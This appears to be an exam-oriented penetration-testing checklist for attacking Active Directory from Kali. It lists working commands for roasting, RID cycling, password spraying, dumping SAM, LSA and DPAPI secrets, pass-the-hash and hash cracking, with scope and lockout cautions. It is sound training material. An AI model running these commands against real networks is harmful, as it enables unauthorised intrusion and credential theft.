# AD by hand — scoped commands and the do-not-skip checklist

Commands for each AD gate, including optional manual follow-up beyond the helpers. Use this when a
script is unavailable, when you want to understand or verify a step, or when a step needs tuning the script
does not expose. Working **from a shell on a domain-joined Windows host** instead of from Kali? Use the
companion [`WINDOWS.md`](field-ad-windows.html) — the same gates with native / PowerView / Rubeus commands. It is also the standing checklist: **every step has a CHECK line — the check is the step.**
Most AD time is lost to steps never run and output never read (a wrong realm, roasting that never ran, AD CS never
checked, a credential-reuse path proposed but never verified). An empty or 0-byte output is a result you record. An unread output is the mistake.

Start with the [AD methodology checklist](field-ad-methodology.html). **The exam supplies a credential: finish Phase 0, then Phase 1 authenticated enumeration. Anonymous discovery is optional and must not delay the supplied identity.** Use this manual for exact commands and checks. Set these once and reuse them:

```bash
DOM=corp.local            # the DNS domain WITH a dot, pasted from the DC banner — never typed from memory
DC=10.10.10.10           # DC IP
U=jdoe ; P='Pass1'       # a domain credential once you have one  (hash: H=<32-hex>, use -H instead of -p)
printf '%s\n' "$DC" >> hosts.txt   # one IP per line; the DC is always in scope
USERS=users.txt          # every username you discover goes here
RUN_ID=$(date -u +%Y%m%dT%H%M%SZ)  # fresh artifact prefix; do not reuse prior ZIPs
```

Hashcat modes used below: **18200** AS-REP · **13100** Kerberoast · **1000** NT hash · **2100** DCC2 cached · **5600** NetNTLMv2. Every crackable format, with its mode and extractor, is in the [cracking reference](field-cracking.html).

---

## Phase 0 — Names, realm, clock and scope

```bash
nxc smb "$DC"                                    # read (domain:xxx.yyy) and (name:HOST) from the banner
ntpdate -q "$DC"                              # offset to the DC (the +/-N.NNN before "+/-"); over 300 s, Kerberos fails
ldapsearch -x -H "ldap://$DC" -s base -b '' defaultNamingContext dnsHostName  # RootDSE
```

- **CHECK:** the banner's `domain:` equals `$DOM` exactly (realm reversed = every Kerberos step fails, NTLM hides it). Add the KDC to `/etc/hosts` and fix the clock if needed:

```bash
KDC_FQDN="<observed-DC-hostname>.$DOM"  # replace placeholder with actual banner/LDAP hostname
BASE_DN="<defaultNamingContext-from-RootDSE>"  # e.g. DC=corp,DC=example,DC=local
echo "$DC  $KDC_FQDN" | sudo tee -a /etc/hosts
sudo timedatectl set-ntp false; sudo ntpdate "$DC"   # over 300 s skew: stop time sync, step the clock to the DC
sudo timedatectl set-ntp true                       # when the Kerberos work is done
```

## Phase 1 — Validate the supplied identity, then enumerate

```bash
nxc smb "$DC" -u "$U" -p "$P"                    # MUST show [+]. [-] STATUS_LOGON_FAILURE = stop and fix the pair
```

- **CHECK:** Record `[+]` if SMB accepts the supplied identity. If SMB is blocked or rejects it, try a **justified observed** LDAP/WinRM service with the same domain context and keep the exact error; do not call the credential invalid from one protocol. `(Pwn3d!)` on the DC suggests administrative SMB access; verify the effective identity and objective before claiming Domain Admin control.

```bash
# Inventory: use BASE_DN returned by RootDSE in Phase 0; if anonymous RootDSE failed, query it with this credential
nxc smb  "$DC" -u "$U" -p "$P" --users --groups --pass-pol
nxc ldap "$DC" -u "$U" -p "$P" --users-export users_dc.txt --dc-list
nxc ldap "$DC" -u "$U" -p "$P" -M get-desc-users          # descriptions — READ THEM, grep misses secrets
ldapsearch -x -H "ldap://$DC" -D "$U@$DOM" -w "$P" -b "$BASE_DN" \
  '(objectClass=user)' sAMAccountName description info memberOf    # fallback / custom filter

# Roasting — run, then inspect command completion, stderr and output files
nxc ldap "$DC" -u "$U" -p "$P" --asreproast asrep.txt
nxc ldap "$DC" -u "$U" -p "$P" --kerberoasting kerb.txt
impacket-GetUserSPNs "$DOM/$U:$P" -dc-ip "$DC" -request -outputfile kerb.txt   # impacket fallback

# Privilege, delegation and configuration flags
nxc ldap "$DC" -u "$U" -p "$P" --admin-count
nxc ldap "$DC" -u "$U" -p "$P" --password-not-required
nxc ldap "$DC" -u "$U" -p "$P" --trusted-for-delegation --find-delegation
nxc ldap "$DC" -u "$U" -p "$P" --gmsa
nxc ldap "$DC" -u "$U" -p "$P" -M maq -M adcs -M obsolete -M get-network
# LAPS: query only observed, assigned computer names; review the installed module help/filter first.
# The adlow/adhigh helpers enforce this assigned-computer limit automatically.
# NetExec pre2k actively tries guessed computer-account passwords. Treat it as a separate, scoped guessing decision after policy and attempt-history review.
# trusts and SMB-signing surface (the enum_trusts / ldap-checker modules were removed in NetExec 1.5.x)
nxc ldap "$DC" -u "$U" -p "$P" --query '(objectClass=trustedDomain)' 'trustPartner trustDirection trustType'

# AD CS — check whether a CA/enrollment endpoint exists; Certipy is installed
certipy-ad find -u "$U@$DOM" -p "$P" -dc-ip "$DC" -vulnerable -stdout     # hash alternative: -hashes NT_HASH_VALUE

# BloodHound — first DC-only; no computer connections outside the assigned list
bloodhound-ce-python -d "$DOM" -u "$U" -p "$P" -dc "$KDC_FQDN" -ns "$DC" -c DCOnly -op "bh-$RUN_ID-dc" --zip
# Once assigned computer FQDNs are known, put one per line in assigned-computers.txt:
bloodhound-ce-python -d "$DOM" -u "$U" -p "$P" -dc "$KDC_FQDN" -ns "$DC" -c All --computerfile assigned-computers.txt -op "bh-$RUN_ID-assigned" --zip
```

- **CHECK:** inspect `asrep.txt` and `kerb.txt` with the command status and stderr. An empty file is a negative only for a completed, correctly scoped query. Validate the hash format before selecting AS-REP `-m 18200` or Kerberoast mode.
- **CHECK:** inspect Certipy exit/stderr and the actual CA/template count. Distinguish no reachable CA, a failed query, and a completed query without a viable path. `ESC1`/`ESC8` are candidates requiring prerequisite and rights validation (see `identity-workflows.html#adcs-taxonomy`).
- **CHECK:** verify the **new** ZIP matches this run ID, imports into the CE GUI, contains one known user/computer and covers the intended assigned hosts. A missing path is not a negative if collection/import failed or scope was incomplete. Recollect under a new identity when rights may have changed.

## Optional A — Anonymous discovery only when it adds information

```bash
# Users and password policy from null and guest sessions
nxc smb "$DC" -u '' -p '' --users --pass-pol
nxc smb "$DC" -u guest -p '' --users --pass-pol
# RID cycling (three ways — any one is enough)
nxc smb "$DC" -u '' -p '' --rid-brute 4000
impacket-lookupsid "$DOM/guest@$DC" -no-pass 4000
rpcclient -U '' -N "$DC" -c 'enumdomusers'
# Only after the user list is populated: validate names and test no-preauth candidates
kerbrute userenum -d "$DOM" --dc "$DC" --safe "$USERS"
impacket-GetNPUsers "$DOM/" -dc-ip "$DC" -usersfile "$USERS" -no-pass -format hashcat -outputfile asrep.txt
```

- **CHECK:** if anonymous discovery is blocked, record that result and continue with the supplied credential. If you use `$USERS`, confirm it exists, contains only justified domain usernames, and is nonempty before a file-driven command.
- **CHECK:** inspect the AS-REP command's exit status, stderr, scope and output path. A zero-byte file is a bounded negative only after a completed, correctly scoped request; otherwise it is unknown. Validate a nonempty hash file's format before cracking.
- **CHECK:** read the lockout threshold from `--pass-pol` and review other controls and account scope. `None`/`0` alone does not establish that guessing is safe; a failed policy query leaves the condition unknown. Check `badPwdCount` and the last bad-password time on the relevant DC when available; per-DC values and replication can differ. Reconcile attempts made by every tool before a deliberate manual guess.

## Optional B — Credential guessing after policy review

```bash
# Only after confirming scope, policy and other controls. One reviewed candidate, logged.
kerbrute passwordspray -d "$DOM" --dc "$DC" "$USERS" 'Season2026!'
nxc smb "$DC" -u "$USERS" -p 'Season2026!' --continue-on-success
```

- **CHECK:** any `[+]` → return to Phase 1 with that new credential. No reported lockout threshold is not a safety guarantee; if policy is uncertain, do not automate guessing.

## Phase 2 — Test each new credential on justified assigned hosts

```bash
# Choose a protocol actually observed on one assigned host; repeat for each justified pair.
HOST=<assigned-host-ip>
nxc smb "$HOST" -u "$U" -p "$P"
nxc winrm "$HOST" -u "$U" -p "$P"   # only if WinRM is exposed
# For a known local account on that host, add --local-auth to SMB/WinRM/RDP/MSSQL.
# Do not add --local-auth to LDAP, SSH or FTP; do not sweep inferred hosts.
nxc smb hosts.txt -u "$U" -p "$P" --shares          # then -M spider_plus on a readable share
nxc smb "$DC"    -u "$U" -p "$P" -M gpp_password -M gpp_autologin   # SYSVOL GPP; use gpp-decrypt on a found cpassword
```

- **CHECK:** read every line. `(Pwn3d!)` is a service-specific admin lead for Phase 3. `winrm`/`rdp` `[+]` is accepted authentication; verify interactive access separately.
- **CHECK:** any password from an app, DB, config or description is an OS credential candidate until an associated host/protocol accepts it.

## Phase 3 — Admin on an assigned host: targeted secrets and identity checks

**A proposed credential reuse is not a result until it is tested.** Associate each recovered secret with its source identity and verify its scope before a cross-host test. The `adhigh` helper maps administration and reads assigned-host access details; with a domain account it also reads accessible LAPS/gMSA/GPP material from the assigned DC. Investigate a high value output with one scoped manual step after verifying the identity and host. NTDS and cross-account reuse are not performed by either helper.

```bash
# Set HOST to one assigned member host where effective admin rights were verified.
nxc smb "$HOST" -u="$U" -p="$P" --sam --lsa --dpapi --loggedon-users
# Add -M lsassy only after reviewing its actual collection scope and prerequisites.

# Only when a recovered secret is credibly associated with this domain identity:
nxc smb "$DC" -d="$DOM" -u="$RECOVERED_U" -H "$RECOVERED_NT"
# A verified admin result on the DC is a separate gate before an NTDS request.
```

- **CHECK:** record each recovered account's origin and likely scope. Test justified host/protocol pairs, with local and domain stores kept separate; return to Phase 1 for a newly verified domain user.
- **CHECK:** cached domain logons (DCC2, from `--lsa`/secretsdump, format `$DCC2$...`) are crackable offline: `hashcat -m 2100 dcc2.txt rockyou.txt` — slow, but it returns the cleartext of domain users who logged on to that host.

## Cached domain credentials — local-admin follow-up

Use this only after confirming effective admin on an **assigned** host. A cached domain logon is a host-local verifier, not an NT hash or a reusable ticket. Record the host, source command, account name, domain and exact output file before choosing an offline crack.

1. Review the targeted `--lsa`/secretsdump output from Phase 3. Locate a line beginning `$DCC2$` and keep the full hash string in a private file; do not paste it into shared notes. If no such line exists, record **not observed in this source**, not “no domain credentials.” A command error or missing artifact is **failed/partial**.
2. Check the format and select Hashcat mode **2100** for DCC2. Use `hashcat --example-hashes` or the [cracking reference](field-cracking.html) when the output format is uncertain. Keep the username/salt attached to the hash; do not strip fields until you have confirmed the tool's expected input format.
3. Run an offline dictionary attempt against that private file, e.g. `hashcat -m 2100 dcc2.txt /usr/share/wordlists/rockyou.txt`, then inspect `hashcat -m 2100 dcc2.txt --show`. A completed attempt with no result is only a bounded negative for that wordlist and mode.
4. If plaintext is recovered, associate it with its **domain account**, then validate one observed service on one assigned host. Record accepted authentication, admin rights and shell access as separate results. Re-enter Phase 1 for a newly verified identity.

**Stop conditions:** do not treat DCC2 as pass-the-hash material, do not test the plaintext against an inferred subnet, and do not call a failed extraction or interrupted crack a negative. The Windows-side source and proof checks are in `field-ad-windows.html`.

## Phase 4 — Proof: capture at the moment of access

From the verified interactive shell, read the proof **from its original location** and capture the value with the target IP in the same screenshot. Submit the value in the exam control panel before time expires; record the exact path and commands in the report.

---

## When a step produces nothing

Nothing is not the same as "nothing there." Before you believe an empty result, check, in this order:
realm (Phase 0 — a frequent cause), clock skew, the exact credential (`[+]` on the DC?), the base DN
(the `defaultNamingContext` returned by RootDSE, not a cheat-sheet's), and the module/flag name against the version you run
(`nxc ldap -L`, `nxc ldap --help`). On a flat domain with no graph path, credential reuse is one
hypothesis to test after checking collection completeness and another independent evidence source.

## Where this maps in the notes

Deep reference for each step: `ad.html` (sections by band) · NetExec module-by-module `nxc-modules.html` ·
tickets and roasting `kerberos-workflows.html` · certificates and delegation `identity-workflows.html` ·
graphs `field-bloodhound.html`. The **tool-by-tool fallback card** is the [AD methodology checklist](../notes-site/field-ad-methodology.html); use it whenever a command is missing, errors, or produces an empty artifact.
